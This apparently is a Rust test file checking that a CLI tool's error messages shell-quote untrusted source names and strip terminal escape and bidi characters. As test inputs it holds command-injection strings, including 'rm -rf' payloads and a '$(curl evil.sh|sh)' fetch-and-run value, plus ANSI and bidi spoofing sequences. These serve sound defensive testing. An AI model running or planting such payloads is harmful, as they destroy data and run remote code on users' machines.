#![cfg(test)]

use super::*;
use std::process::Command;

/// NS-25/NS-26: the kind wording in the two errors is built from
/// `ItemKind::ALL`, and `ALL` covers every variant.
#[test]
fn kind_word_lists_cover_every_kind() {
    // spec: NS-25 NS-26
    let invalid = MindError::InvalidItemRef { name: "x".into() }.to_string();
    let reserved = MindError::ReservedPrefix { prefix: "x".into() }.to_string();
    for k in ItemKind::ALL {
        let w = k.as_str();
        assert_eq!(ItemKind::parse(w), Some(k), "ALL round-trips through parse");
        assert!(invalid.contains(&format!("'{w}:name'")), "{invalid}");
        assert!(reserved.contains(w), "{reserved}");
    }
    assert_eq!(
        ItemKind::word_list(),
        "skill, agent, rule, command, workflow, tool, resource"
    );
    // An exhaustive match: adding a variant breaks the build here until
    // ALL (and this test) are updated.
    for k in ItemKind::ALL {
        match k {
            ItemKind::Skill
            | ItemKind::Agent
            | ItemKind::Rule
            | ItemKind::Command
            | ItemKind::Workflow
            | ItemKind::Tool
            | ItemKind::Resource => {}
        }
    }
    assert_eq!(ItemKind::ALL.len(), 7);
}

/// LNK-20/WF-6: the two link-refusal messages carry the remedy and the
/// corrected link-form wording.
#[test]
fn link_refusal_messages_carry_the_remedy() {
    // spec: LNK-20 WF-6
    let wf = MindError::LinkKindNotSupported {
        source_name: "s".into(),
        path: "workflows/x.js".into(),
    }
    .to_string();
    for needle in [
        "mind probe <name>",
        "mind learn <ref>",
        "--add-root",
        "a blob link takes a .md file, a tree link takes a skill directory",
    ] {
        assert!(wf.contains(needle), "{needle}: {wf}");
    }
    let js = MindError::LinkNotLinkableFile {
        source_name: "s".into(),
        path: "x.js".into(),
    }
    .to_string();
    assert!(js.contains("meld the repo instead"), "{js}");
    assert!(js.contains("JavaScript file"), "{js}");
    assert!(!js.contains("names a workflow"), "{js}");
    let reserved = MindError::ReservedPrefix { prefix: "p".into() }.to_string();
    assert!(reserved.contains("future kind"), "{reserved}");
    assert!(
        MindError::InvalidItemRef { name: "x".into() }
            .to_string()
            .contains("or 'owner/repo#name')")
    );
}

/// The `HooksNotRun` single-identity remedy (HOOK-106) quotes the resolved
/// identity rather than interpolating it bare: a source/item identity
/// carrying shell metacharacters must not appear unquoted in the printed
/// "re-run with ..." command. Fails against the unfixed
/// `format!("... {one} ...")` interpolation, which would place the raw
/// `;`/`$(...)`/backtick text straight into the message.
#[test]
fn hooks_not_run_message_shell_quotes_the_single_resolved_identity() {
    // spec: HOOK-106
    let evil = "evil; rm -rf /tmp/x".to_string();
    let msg = hooks_not_run_message("target-as-typed", "install", 1, std::slice::from_ref(&evil));
    assert!(
        msg.contains(&shell_quote(&evil)),
        "the remedy must carry the shell-quoted identity: {msg}"
    );
    assert!(
        !msg.contains("run evil; rm -rf /tmp/x --event"),
        "the remedy must never place the identity bare (unquoted) into the \
             runnable command: {msg}"
    );
}

/// The multi-identity remedy (HOOK-106/107) quotes every resolved identity
/// in its parenthetical list, not just the first. `c` carries an embedded
/// single quote (unlike `a`/`b`, which have no metacharacter `shell_quote`
/// would actually need to escape) so that `shell_quote(c)` and a naive bare
/// `'{c}'` interpolation produce DIFFERENT text: without this case, `a` and
/// `b` alone would pass against the unfixed bare `'{n}'` interpolation too,
/// since quoting a value with no embedded quote is a no-op either way.
#[test]
fn hooks_not_run_message_shell_quotes_every_resolved_identity_in_the_list() {
    // spec: HOOK-106 HOOK-107
    let a = "one; touch /tmp/a".to_string();
    let b = "two`whoami`".to_string();
    let c = "x'; rm -rf ~; echo '".to_string();
    let msg = hooks_not_run_message("glob*", "install", 3, &[a.clone(), b.clone(), c.clone()]);
    assert!(msg.contains(&shell_quote(&a)), "{msg}");
    assert!(msg.contains(&shell_quote(&b)), "{msg}");
    assert!(msg.contains(&shell_quote(&c)), "{msg}");
    assert!(!msg.contains("(one; touch /tmp/a"), "{msg}");
    // `shell_quote(c)` closes/escapes/reopens the embedded quote with the
    // `'\''` idiom; a bare `'{c}'` interpolation would instead close the
    // frame early at `c`'s first `'`, leaving `; rm -rf ~; echo ''`
    // reachable as unquoted shell text.
    assert!(
        !msg.contains("'x'; rm -rf ~; echo ''"),
        "must never carry the broken bare `'{{n}}'` interpolation of the \
             single-quote-carrying identity: {msg}"
    );
}

/// HOOK-106/107/108: an incoherent "0 matched target(s)" remedy never
/// renders -- `hooks_not_run_message` is only ever reached with a non-empty
/// `resolved` (both `run_source_hooks` and `run_item_hooks` build
/// `MindError::HooksNotRun` only after at least one contributor pushed a
/// resolved identity), and this pins the invariant with a `debug_assert`
/// so a future construction site that violates it fails loudly in
/// debug/test builds rather than emitting self-contradictory text.
#[test]
#[should_panic(expected = "resolved must never be empty")]
fn hooks_not_run_message_asserts_resolved_is_never_empty() {
    // spec: HOOK-106
    let _ = hooks_not_run_message("target", "install", 0, &[]);
}

/// CLI-225: `LearnPatternNoMatch`'s remedy is its own suggested `mind probe`
/// command, and the source identity it carries is source-controlled: an
/// item-link identity is `host/owner/repo#<item_path>`, and `item_path` is
/// validated only against traversal, not shell metacharacters, so a
/// hostile repo can make this exact identity the source name (e.g. by
/// shipping `skills/x$(curl evil.sh|sh)/SKILL.md`). Before the fix, the
/// identity was interpolated bare into the backticked command, so pasting
/// mind's own advice ran the attacker's payload. This asserts the
/// occurrence inside the backticked command is quoted and the payload
/// cannot break out of it.
#[test]
fn learn_no_match_message_shell_quotes_the_source_identity_in_the_command() {
    // spec: CLI-225 CLI-236
    let evil = "github.com/o/r#skills/x$(curl evil.sh|sh)";
    let msg = learn_no_match_message("review", evil);

    assert!(
        msg.contains(&format!(
            "mind probe --source {} --no-tui",
            shell_quote(evil)
        )),
        "the printed remedy must carry the shell-quoted identity: {msg}"
    );
    assert!(
        !msg.contains("--source github.com/o/r#skills/x$(curl evil.sh|sh) --no-tui"),
        "the identity must never appear bare (unquoted) inside the runnable command: {msg}"
    );

    // Belt-and-braces: run the exact quoted form the message carries
    // through a real shell and confirm the embedded `$(...)` never
    // executes -- it must round-trip byte-for-byte instead.
    if Command::new("sh").arg("-c").arg("true").status().is_err() {
        return;
    }
    let quoted = shell_quote(evil);
    let output = Command::new("sh")
        .arg("-c")
        .arg(format!("printf '%s' {quoted}"))
        .output()
        .expect("sh -c must run");
    assert_eq!(
        String::from_utf8_lossy(&output.stdout),
        evil,
        "the shell must see the identity back exactly as given, proving the \
             embedded `$(...)` was passed through literally rather than executed"
    );
}

/// The prose mentions of `pattern` and `source_name` (outside the
/// backticked command) stay bare, matching pinned text 3: only the
/// command occurrence needs quoting, and quoting the prose too would make
/// the message harder to read for the common (non-hostile) case.
#[test]
fn learn_no_match_message_leaves_prose_mentions_bare() {
    // spec: CLI-236
    let msg = learn_no_match_message("review", "my-source");
    assert!(
        msg.contains("--learn pattern 'review' matches no item in source 'my-source'"),
        "{msg}"
    );
    assert!(
        msg.contains("run `mind probe --source 'my-source' --no-tui` to list what it offers"),
        "{msg}"
    );
}

/// L4(a): the `--add-root` caveat is part of the pinned message text --
/// the flag only takes effect at the meld that first registers a source,
/// so after a `--learn` miss (which happens on an already-registered
/// source) it is silently ignored unless the caller unmelds first.
#[test]
fn learn_no_match_message_states_the_add_root_ordering_caveat() {
    // spec: CLI-236
    let msg = learn_no_match_message("review", "my-source");
    assert!(
        msg.contains(
            "needs `--add-root <dir>` at the meld that registers the source \
                 (`unmeld` first if it is already melded)"
        ),
        "{msg}"
    );
}

/// M1/CLI-236: the message points at `mind probe --source <name> --no-tui`
/// (which lists what a source OFFERS), never `mind recall` (which lists
/// what is INSTALLED and, after a no-match, would report an empty listing
/// that contradicts the message's own claim).
#[test]
fn learn_no_match_message_never_suggests_recall() {
    // spec: CLI-236
    let msg = learn_no_match_message("review", "my-source");
    assert!(!msg.contains("mind recall"), "{msg}");
    assert!(msg.contains("mind probe --source"), "{msg}");
}

// HARN-1/HARN-4: the new lobe-related errors render actionable messages
// (the kind/preset list and the add-needs-a-target hint).
#[test]
fn lobe_errors_render_actionable_messages() {
    // spec: HARN-1
    // spec: HARN-4
    let unknown_kind = MindError::UnknownKind {
        kind: "wizard".into(),
    }
    .to_string();
    assert!(unknown_kind.contains("wizard"), "{unknown_kind}");
    for kind in crate::kind::ItemKind::ALL {
        assert!(
            unknown_kind.contains(kind.as_str()),
            "UnknownKind must list every valid kind: {unknown_kind}"
        );
    }

    let unknown_preset = MindError::UnknownPreset {
        name: "emacs".into(),
    }
    .to_string();
    assert!(unknown_preset.contains("emacs"), "{unknown_preset}");
    // spec: HARN-4 -- the real presets, every one of the table's names.
    assert!(
        unknown_preset.contains("gemini, codex, universal, devin, devin-cli, windsurf"),
        "UnknownPreset must list the valid presets: {unknown_preset}"
    );
    assert!(
        !unknown_preset.contains("antigravity"),
        "UnknownPreset must not mention removed presets: {unknown_preset}"
    );

    let needs_target = MindError::LobeTargetRequired.to_string();
    assert!(
        needs_target.contains("path") && needs_target.contains("--preset"),
        "LobeTargetRequired must mention both a path and --preset: {needs_target}"
    );
}

#[test]
fn namespace_locked_displays_items_and_forget_hint() {
    // spec: NS-30 CLI-161 - the lock error names the source, lists every
    // installed item, and directs the user to `mind forget` before changing
    // the namespace.
    let e = MindError::NamespaceLocked {
        src_name: "github.com/acme/agents".into(),
        items: vec!["skill:review".into(), "agent:dev".into()],
    }
    .to_string();
    assert!(e.contains("github.com/acme/agents"), "{e}");
    assert!(
        e.contains("skill:review") && e.contains("agent:dev"),
        "must list every installed item: {e}"
    );
    assert!(e.contains("forget"), "must direct the user to forget: {e}");
    assert!(e.contains("namespace"), "must mention the namespace: {e}");
}

#[test]
fn hook_failed_displays_identity_and_command() {
    // spec: HOOK-30
    let e = MindError::HookFailed {
        event: "install",
        label: "install".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "make install".into(),
        status: None,
        reason: "boom".into(),
        streamed: false,
    };
    let msg = e.to_string();
    assert!(msg.contains("github.com/acme/tools"), "msg: {msg}");
    assert!(msg.contains("make install"), "msg: {msg}");
    assert!(msg.contains("boom"), "msg: {msg}");
}

// Display names the hook's own event, not a hardcoded "install", so a
// failing uninstall or build hook is not reported as an install one.
#[test]
fn hook_failed_displays_its_own_event_not_hardcoded_install() {
    // spec: HOOK-30
    let e = MindError::HookFailed {
        event: "uninstall",
        label: "uninstall".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "make uninstall".into(),
        status: None,
        reason: String::new(),
        streamed: true,
    };
    let msg = e.to_string();
    assert!(
        msg.starts_with("uninstall hook for source 'github.com/acme/tools'"),
        "message must lead with the uninstall event: {msg}"
    );
    // Note "uninstall hook" itself contains "install hook", so the check
    // that this is not the install message has to be anchored.
    assert!(
        !msg.starts_with("install hook"),
        "message must not report an uninstall hook as an install one: {msg}"
    );
}

// A source hook carries an author-chosen label (its `[[hooks]].name`, or
// the command itself when it has none, HOOK-51), which is what the output
// frame is headed with. The message names both: the event says what failed,
// the quoted label says which frame to look at. Without the event a source
// install hook with no name would report as "'exit 1' hook", naming the
// command twice and the lifecycle event not at all.
#[test]
fn hook_failed_names_both_event_and_label_when_they_differ() {
    // spec: HOOK-30
    let e = MindError::HookFailed {
        event: "install",
        label: "exit 1".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "exit 1".into(),
        status: None,
        reason: String::new(),
        streamed: true,
    };
    let msg = e.to_string();
    assert!(
        msg.starts_with("install hook 'exit 1' for source 'github.com/acme/tools'"),
        "message must name the event and the frame's label: {msg}"
    );
}

// spec: HOOK-30
// A silent hook failure (no stdout/stderr) must render "(no output)" so the
// error message does not point at framed output blocks that were never printed.
#[test]
fn hook_failed_silent_exit_renders_no_output() {
    let e = MindError::HookFailed {
        event: "install",
        label: "install".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "exit 1".into(),
        status: None,
        reason: String::new(),
        streamed: false,
    };
    let msg = e.to_string();
    assert!(
        msg.contains("(no output)"),
        "silent failure must say '(no output)', not 'see the hook's output above': {msg}"
    );
    assert!(
        !msg.contains("see the hook"),
        "must not point to framed output when nothing was printed: {msg}"
    );
}

// spec: HOOK-30
// A hook failure with stderr content must include that content in the message,
// not the "(no output)" fallback.
#[test]
fn hook_failed_with_stderr_renders_stderr_not_no_output() {
    let e = MindError::HookFailed {
        event: "install",
        label: "install".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "make install".into(),
        status: None,
        reason: "some diagnostic".into(),
        streamed: false,
    };
    let msg = e.to_string();
    assert!(
        msg.contains("some diagnostic"),
        "stderr content must appear in the message: {msg}"
    );
    assert!(
        !msg.contains("(no output)"),
        "must not say '(no output)' when stderr was captured: {msg}"
    );
}

// spec: HOOK-30
// When a hook produced output that was already streamed to the terminal
// (`streamed` true), HookFailed must say "its output, if any, is in the frame above" rather
// than the misleading "(no output)" -- even when stderr is empty, because
// the diagnostics were already visible on screen.
#[test]
fn hook_failed_with_streamed_points_at_the_frame_not_no_output() {
    let e = MindError::HookFailed {
        event: "install",
        label: "install".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "make install".into(),
        status: None,
        reason: String::new(),
        streamed: true,
    };
    let msg = e.to_string();
    assert!(
        msg.contains("its output, if any, is in the frame above"),
        "streamed=true must point at the frame: {msg}"
    );
    assert!(
        !msg.contains("(no output)"),
        "must not say '(no output)' when output was already shown: {msg}"
    );
    // Identity and command must still appear.
    assert!(
        msg.contains("github.com/acme/tools"),
        "missing identity: {msg}"
    );
    assert!(msg.contains("make install"), "missing command: {msg}");
}

// NS-43 / NS-45: SkillCollision lists all conflicting items, names the
// existing source for each, and suggests --namespace with the repo name.
#[test]
fn skill_collision_renders_conflict_list_and_namespace_hint() {
    // spec: NS-43 NS-45
    let e = MindError::SkillCollision {
        conflicts: vec![
            (
                "skill".into(),
                "review".into(),
                "github.com/acme/agents".into(),
            ),
            (
                "rule".into(),
                "style".into(),
                "github.com/acme/rules".into(),
            ),
        ],
        suggested: "acme".into(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("name collision"),
        "must contain 'name collision': {msg}"
    );
    assert!(
        msg.contains("skill:review"),
        "must list skill:review: {msg}"
    );
    assert!(msg.contains("rule:style"), "must list rule:style: {msg}");
    assert!(
        msg.contains("github.com/acme/agents"),
        "must name the existing source: {msg}"
    );
    assert!(
        msg.contains("--namespace 'acme'"),
        "must suggest --namespace with the shell-quoted repo name (CLI-225): {msg}"
    );
}

// L18: `DuplicateItem`, `InvalidRoot`, and `PluginDirectoryMissing` carry
// source-controlled fields (`source_name`, `root`, `path`, `name`) that `main.rs` prints verbatim via
// `eprintln!("error: {err}")`, so a hostile repo's own rejection must not
// carry attacker escape bytes to the terminal.
#[test]
fn errors_about_a_sources_layout_sanitize_source_controlled_fields() {
    // spec: DSC-95
    let evil = "\x1b[31mevil\u{202E}".to_string();

    let dup = MindError::DuplicateItem {
        source_name: evil.clone(),
        kind: ItemKind::Skill,
        name: evil.clone(),
    }
    .to_string();
    assert!(!dup.contains('\x1b'), "must strip raw ESC: {dup:?}");
    assert!(!dup.contains('\u{202E}'), "must strip raw bidi: {dup:?}");
    assert!(dup.contains("evil"), "must still name the value: {dup}");

    let root = MindError::InvalidRoot {
        source_name: evil.clone(),
        root: evil.clone(),
    }
    .to_string();
    assert!(!root.contains('\x1b'), "must strip raw ESC: {root:?}");
    assert!(!root.contains('\u{202E}'), "must strip raw bidi: {root:?}");
    assert!(root.contains("evil"), "must still name the value: {root}");

    // spec: MKT-19
    let plugin = MindError::PluginDirectoryMissing {
        source_name: evil.clone(),
        path: evil,
    }
    .to_string();
    assert!(!plugin.contains('\x1b'), "must strip raw ESC: {plugin:?}");
    assert!(
        !plugin.contains('\u{202E}'),
        "must strip raw bidi: {plugin:?}"
    );
    assert!(
        plugin.contains("lists the plugin at 'evil'"),
        "must still name the value: {plugin}"
    );
}

/// A git failure's message sanitizes the remote's stderr (its `remote:`
/// lines), the url, and the args wherever the error is printed, and keeps the
/// stderr's lines as lines.
// spec: CLI-186
#[test]
fn git_failure_message_strips_escapes_and_keeps_lines() {
    let err = MindError::Git {
        url: "https://evil.example/\x1b]0;t\x07r".to_string(),
        args: vec!["fetch".to_string(), "\x1b[2Jorigin".to_string()],
        status: None,
        stderr: "remote: \x1b[31mspoofed\u{202E}\nfatal: done\x1b]8;;".to_string(),
    }
    .to_string();
    assert!(!err.contains('\x1b'), "must strip raw ESC: {err:?}");
    assert!(!err.contains('\u{202E}'), "must strip raw bidi: {err:?}");
    assert!(
        err.contains("remote: spoofed\nfatal: done"),
        "lines stay lines: {err:?}"
    );
    assert!(
        err.starts_with("git fetch origin failed for https://evil.example/r"),
        "{err:?}"
    );
}

// spec: HOOK-30
// streamed=true takes priority over a non-empty stderr field (the field
// is empty in production but this guards the priority rule explicitly).
#[test]
fn hook_failed_streamed_priority_over_stderr_content() {
    let e = MindError::HookFailed {
        event: "install",
        label: "install".into(),
        owner: "source 'github.com/acme/tools'".into(),
        command: "make install".into(),
        status: None,
        reason: "some content".into(),
        streamed: true,
    };
    let msg = e.to_string();
    assert!(
        msg.contains("its output, if any, is in the frame above"),
        "streamed=true must take priority: {msg}"
    );
    assert!(
        !msg.contains("(no output)"),
        "must not say '(no output)': {msg}"
    );
}

#[test]
fn item_not_found_no_sources_hints_meld() {
    // When no sources are melded, the error must direct the user to `mind meld`
    // rather than `mind sync` (which would be useless with no sources).
    let e = MindError::ItemNotFound {
        query: "review".into(),
        sources: 0,
    }
    .to_string();
    assert!(e.contains("review"), "must include query: {e}");
    assert!(
        e.contains("meld"),
        "no-sources hint must mention `meld`: {e}"
    );
    assert!(
        !e.contains("sync"),
        "no-sources path must not suggest `sync`: {e}"
    );
}

// spec: CLI-179
#[test]
fn item_not_found_with_sources_hints_probe_not_sync() {
    // With sources present the hint directs the user to probe; sync is not
    // mentioned because syncing cannot surface an item that does not exist.
    let e = MindError::ItemNotFound {
        query: "review".into(),
        sources: 3,
    }
    .to_string();
    assert!(
        e.contains("no item matches 'review' across 3 melded source(s)"),
        "must include the query and source count: {e}"
    );
    assert!(e.contains("probe"), "must mention `probe`: {e}");
    // sync must not appear -- it cannot help a name that will never exist.
    assert!(
        !e.contains("sync"),
        "with sources must not mention `sync`: {e}"
    );
    // Must not suggest running `mind meld` (only appropriate when sources == 0).
    // The word "melded" may appear in the count phrase "across N melded source(s)".
    assert!(
        !e.contains("mind meld") && !e.contains("meld <"),
        "with sources must not suggest `meld`: {e}"
    );
}

#[test]
fn source_derived_paths_and_messages_are_stripped_in_the_error_itself() {
    // spec: DSC-95 -- whatever the construction site did, these variants
    // strip the path (a clone path carries source-controlled components) and
    // any echoed source text before it reaches the terminal.
    let path = PathBuf::from("/m/sources/h/o\u{1b}[2J/r\u{202e}/mind.toml");
    let msg = "bad\u{1b}[31m value\nline two\u{7}".to_string();
    let errs = [
        MindError::MindToml {
            path: path.clone(),
            msg: msg.clone(),
        },
        MindError::Toml {
            path: path.clone(),
            msg: "plain".into(),
        },
        MindError::Manifest {
            path: path.clone(),
            msg: msg.clone(),
        },
        MindError::MetadataTooLarge {
            path: path.clone(),
            limit: 10,
        },
        MindError::io(&path, std::io::Error::other("boom")),
        MindError::MindTomlTooNew {
            path: path.clone(),
            required: "9\u{1b}[0m".into(),
            running: "0.1".into(),
            msg: msg.clone(),
        },
        MindError::LinkOccupied {
            path: "/c/skills/x\u{1b}[2J".into(),
            forceable: true,
        },
        MindError::ExpandsIgnoredFile {
            item: "skill:x\u{1b}".into(),
            file: "a\u{202e}.md".into(),
            entry: "*\u{7}".into(),
        },
        MindError::UnsafeClonePath {
            path: path.clone(),
            identity: "h/o\u{1b}/r".into(),
        },
    ];
    for err in errs {
        let shown = err.to_string();
        assert!(
            shown
                .lines()
                .all(|l| !crate::sanitize::has_blocked_chars(l) && !l.chars().any(char::is_control)),
            "{shown:?}"
        );
    }
    // The message's own line breaks survive.
    let shown = MindError::MindToml { path, msg }.to_string();
    assert!(shown.contains("value\nline two"), "{shown:?}");
}

// L17 (partial): a plain ASCII query gets no non-printing-character hint --
// the hint only fires when it would actually explain something.
#[test]
fn item_not_found_plain_query_has_no_non_printing_hint() {
    // spec: DSC-95
    let e = MindError::ItemNotFound {
        query: "review".into(),
        sources: 1,
    }
    .to_string();
    assert!(
        !e.contains("non-printing"),
        "a plain query must not carry the non-printing-character hint: {e}"
    );
}

// L17 (partial): DSC-95 sanitizes an installed name's *display* (e.g. in
// `recall`) while keeping the raw name as identity, so `mind recall` can
// show what looks like `skill:review` while `mind forget skill:review`
// (the sanitized text, typed back) fails with "not installed" -- an
// unfalsifiable-looking contradiction unless the message explains why. A
// ref carrying a character DSC-95 would strip gets a hint naming that
// possibility.
#[test]
fn item_not_found_and_not_installed_hint_non_printing_characters() {
    // spec: DSC-95
    let evil = "review\u{200B}".to_string(); // zero-width space: invisible

    let not_found = MindError::ItemNotFound {
        query: evil.clone(),
        sources: 2,
    }
    .to_string();
    assert!(
        not_found.contains("non-printing"),
        "ItemNotFound must hint at a non-printing character: {not_found}"
    );

    let not_installed = MindError::NotInstalled { name: evil }.to_string();
    assert!(
        not_installed.contains("not installed"),
        "must still say 'not installed': {not_installed}"
    );
    assert!(
        not_installed.contains("non-printing"),
        "NotInstalled must hint at a non-printing character: {not_installed}"
    );
}

// U37: SourceNotFound must name the next command, mirroring ItemNotFound's
// house style (CLI-179), so a typo'd source name points somewhere useful.
#[test]
fn source_not_found_hints_recall_sources() {
    let e = MindError::SourceNotFound {
        name: "jaemk/minds".into(),
        near: Vec::new(),
    }
    .to_string();
    assert!(e.contains("jaemk/minds"), "must include the name: {e}");
    assert!(
        e.contains("mind recall --sources"),
        "must hint the exact next command: {e}"
    );
}

// L9: `SourceNotFound` is reachable both from an exact-name source lookup
// and from a glob selector (`mind sync 'acme/*'`) that matched nothing.
// The old wording ("no source named '{name}' is melded") asserts
// something is literally *named* the given string -- false for a
// selector, and it invites the reader to conclude glob selectors are
// unsupported. The new wording must not claim anything is "named" the
// selector.
#[test]
fn source_not_found_selector_wording_does_not_claim_a_name() {
    let e = MindError::SourceNotFound {
        name: "acme/*".into(),
        near: Vec::new(),
    }
    .to_string();
    assert!(e.contains("acme/*"), "must include the selector: {e}");
    assert!(
        !e.contains("no source named"),
        "must not claim a selector is a literal name: {e}"
    );
    assert!(
        e.contains("no melded source matches"),
        "must phrase this as 'matches', covering both an exact name and a \
             selector without lying about either: {e}"
    );
}

// U37: UnknownLobe must likewise name the next command.
#[test]
fn unknown_lobe_hints_config_lobes_list() {
    let e = MindError::UnknownLobe {
        path: "/no/such/lobe".into(),
    }
    .to_string();
    assert!(e.contains("/no/such/lobe"), "must include the path: {e}");
    assert!(
        e.contains("mind config lobes list"),
        "must hint the exact next command: {e}"
    );
}

#[test]
fn link_occupied_includes_force_hint() {
    // spec: LIFE-41 -- the `--force` remedy must be surfaced in the error.
    let e = MindError::LinkOccupied {
        path: "/home/user/.claude/skills/foo".into(),
        forceable: true,
    }
    .to_string();
    assert!(
        e.contains("--force"),
        "LinkOccupied must mention --force: {e}"
    );
    assert!(
        e.contains("/home/user/.claude/skills/foo"),
        "must include the path: {e}"
    );
}

#[test]
fn digest_mismatch_includes_url_and_digests() {
    // spec: STO-47
    let e = MindError::DigestMismatch {
        url: "https://example.com/mind-0.1.0.tar.gz".into(),
        expected: "abc123".into(),
        actual: "def456".into(),
    }
    .to_string();
    assert!(e.contains("abc123"), "must include expected digest: {e}");
    assert!(e.contains("def456"), "must include actual digest: {e}");
    assert!(
        e.contains("https://example.com/mind-0.1.0.tar.gz"),
        "must include URL: {e}"
    );
}

#[test]
fn signature_verification_failed_names_reason_and_kind() {
    // spec: STO-88
    let e = MindError::SignatureVerificationFailed {
        reason: "SignatureError: no matching signature".into(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("no matching signature"),
        "must include the reason: {msg}"
    );
    assert!(
        msg.contains("aborting"),
        "must say evolve is aborting: {msg}"
    );
    assert_eq!(e.kind(), "signature-verification-failed");
}

#[test]
fn state_too_new_names_file_and_versions() {
    // spec: STO-51
    let e = MindError::StateTooNew {
        what: "sources.json",
        found: 3,
        supported: 1,
    }
    .to_string();
    assert!(e.contains("sources.json"), "must name the file: {e}");
    assert!(
        e.contains("uses schema version 3 but this mind only supports up to version 1"),
        "must name the found and supported versions: {e}"
    );
    // The remedy points at the actual self-update verb (`mind evolve`);
    // `mind upgrade` upgrades installed items, not the binary.
    assert!(e.contains("mind evolve"), "must suggest `mind evolve`: {e}");
    // L11: `mind evolve` alone strands a user whose state was written by a
    // locally built binary newer than the latest release (`evolve` would
    // just report "up to date"), so a second remedy names the real fix.
    assert!(
        e.contains("newer") && e.contains("that wrote it"),
        "must also suggest using the newer mind that wrote the state: {e}"
    );
}

// The self-update verb is `evolve`, not `upgrade` (which upgrades installed
// items); the remedy must name the actual verb.
#[test]
fn incompatible_version_remedy_points_at_evolve() {
    // spec: DSC-40
    let e = MindError::IncompatibleVersion {
        source_name: "github.com/acme/agents".into(),
        required: "0.30.0".into(),
        running: "0.22.0".into(),
    }
    .to_string();
    assert!(e.contains("github.com/acme/agents"), "{e}");
    assert!(e.contains("0.30.0") && e.contains("0.22.0"), "{e}");
    assert!(
        e.contains("mind evolve"),
        "must suggest `mind evolve`, not `mind upgrade`: {e}"
    );
    assert!(
        !e.contains("upgrade mind"),
        "must not say 'upgrade mind' (upgrade upgrades items, not the binary): {e}"
    );
}

// spec: LIFE-46 CLI-225 -- the rename-collision refusal names both
// colliding occupants and both real remedies, rather than reusing
// `AmbiguousItem`'s "query"/"matches" phrasing (which implies a search the
// user never performed) with no remedy at all. The forget remedy also
// shell-quotes `key` (CLI-225); see
// `upgrade_rename_collision_remedy_shell_quotes_the_forget_argument` below
// for the full injection-inertness proof.
#[test]
fn upgrade_rename_collision_names_both_occupants_and_both_remedies() {
    let e = MindError::UpgradeRenameCollision {
        key: "skill:review".into(),
        existing: "skill:old:review".into(),
        existing_source: "github.com/acme/x".into(),
        incoming: "skill:jx:review".into(),
        incoming_source: "github.com/acme/y".into(),
    };
    let msg = e.to_string();
    assert!(
        msg.contains("skill:review"),
        "must name the target key: {msg}"
    );
    assert!(
        msg.contains("github.com/acme/x"),
        "must name the existing occupant's source: {msg}"
    );
    assert!(
        msg.contains("skill:jx:review"),
        "must name the incoming item: {msg}"
    );
    assert!(
        msg.contains("github.com/acme/y"),
        "must name the incoming item's source: {msg}"
    );
    assert!(
        msg.contains(&format!("mind forget {}", shell_quote("skill:old:review"))),
        "must give the forget remedy, shell-quoted per CLI-225: {msg}"
    );
    assert!(
        msg.contains(&format!(
            "`mind unmeld {}` and meld it again with `--namespace <prefix>`",
            shell_quote("github.com/acme/y")
        )),
        "must give the re-namespace remedy: {msg}"
    );
    // Must not be phrased as a user-typed query/match list (AmbiguousItem's
    // house style), since no query was ever typed here.
    assert!(
        !msg.contains("is ambiguous; matches:"),
        "must not reuse AmbiguousItem's query/matches phrasing: {msg}"
    );
    assert_eq!(e.kind(), "upgrade-rename-collision");
}

// M14: `UnsafeName`'s Display strips ANSI/control/bidi characters for
// display (the pattern `unsafe_prefix_error_mentions_prefix` below pins
// for `UnsafePrefix`) while still naming the value, and the cause list
// covers a NUL byte and an empty name, not just path traversal --
// `install/`'s raise site fires on all three, so a name that failed for
// carrying a NUL must not be paired with a cause that plainly does not
// apply to it.
#[test]
fn unsafe_name_error_strips_escape_and_bidi_characters_but_still_names_the_value() {
    // spec: NS-28
    let e = MindError::UnsafeName {
        name: "..\u{202E}\x1b[31m".into(),
    }
    .to_string();
    assert!(
        !e.contains('\x1b'),
        "must not carry the raw ESC byte: {e:?}"
    );
    assert!(
        !e.contains('\u{202E}'),
        "must not carry the raw bidi-override code point: {e:?}"
    );
    // The path-traversal prefix (the printable part of the payload) still
    // appears, so the value is nameable rather than fully swallowed.
    assert!(e.contains(".."), "must still name the value: {e}");
    // The cause list must cover NUL and empty, not just path traversal
    // (install/'s raise site fires on all three).
    assert!(
        e.contains("NUL") && e.contains("empty"),
        "cause list must mention NUL and empty: {e}"
    );
    // Since stripping changed the displayed value, the message must say so.
    assert!(
        e.contains("stripped"),
        "must note the name was stripped for display: {e}"
    );
}

#[test]
fn unsafe_prefix_error_mentions_prefix() {
    // spec: NS-28
    let e = MindError::UnsafePrefix {
        prefix: "../evil".into(),
    }
    .to_string();
    assert!(e.contains("../evil"), "must include the prefix: {e}");
}

// M13: a melded repo's `[source].namespace` reaches `UnsafePrefix`, so a
// rejected prefix carrying a bidi-spoofing/ANSI payload must not be
// interpolated raw into the rejection message itself -- otherwise the
// rejection meant to stop the spoofing attempt becomes the delivery
// mechanism for it. The cause list must also mention invisible/bidi/
// zero-width characters generically (not a fixed enumeration), since the
// blocked set lives in `sanitize.rs` and can grow.
#[test]
fn unsafe_prefix_error_strips_bidi_and_ansi_payload_from_the_prefix() {
    // spec: NS-28
    let e = MindError::UnsafePrefix {
        prefix: "\u{202E}\x1b[31mevil".into(),
    }
    .to_string();
    assert!(
        !e.contains('\x1b'),
        "must not carry the raw ESC byte: {e:?}"
    );
    assert!(
        !e.contains('\u{202E}'),
        "must not carry the raw bidi-override code point: {e:?}"
    );
    assert!(e.contains("evil"), "must still name the value: {e}");
    assert!(
        e.contains("an invisible, bidi, or zero-width character"),
        "cause list must mention invisible/bidi/zero-width characters: {e}"
    );
}

// spec: CLI-182
// kind() returns stable, non-empty kebab-case slugs. Spot-check a
// representative sample; the exhaustive match in the impl guarantees every
// variant has a slug.
#[test]
fn kind_slugs_are_stable() {
    assert_eq!(
        MindError::ItemNotFound {
            query: "x".into(),
            sources: 0
        }
        .kind(),
        "item-not-found"
    );
    assert_eq!(
        MindError::DigestMismatch {
            url: "u".into(),
            expected: "e".into(),
            actual: "a".into()
        }
        .kind(),
        "digest-mismatch"
    );
    assert_eq!(
        MindError::SelfUpdatePolicy { detail: "d".into() }.kind(),
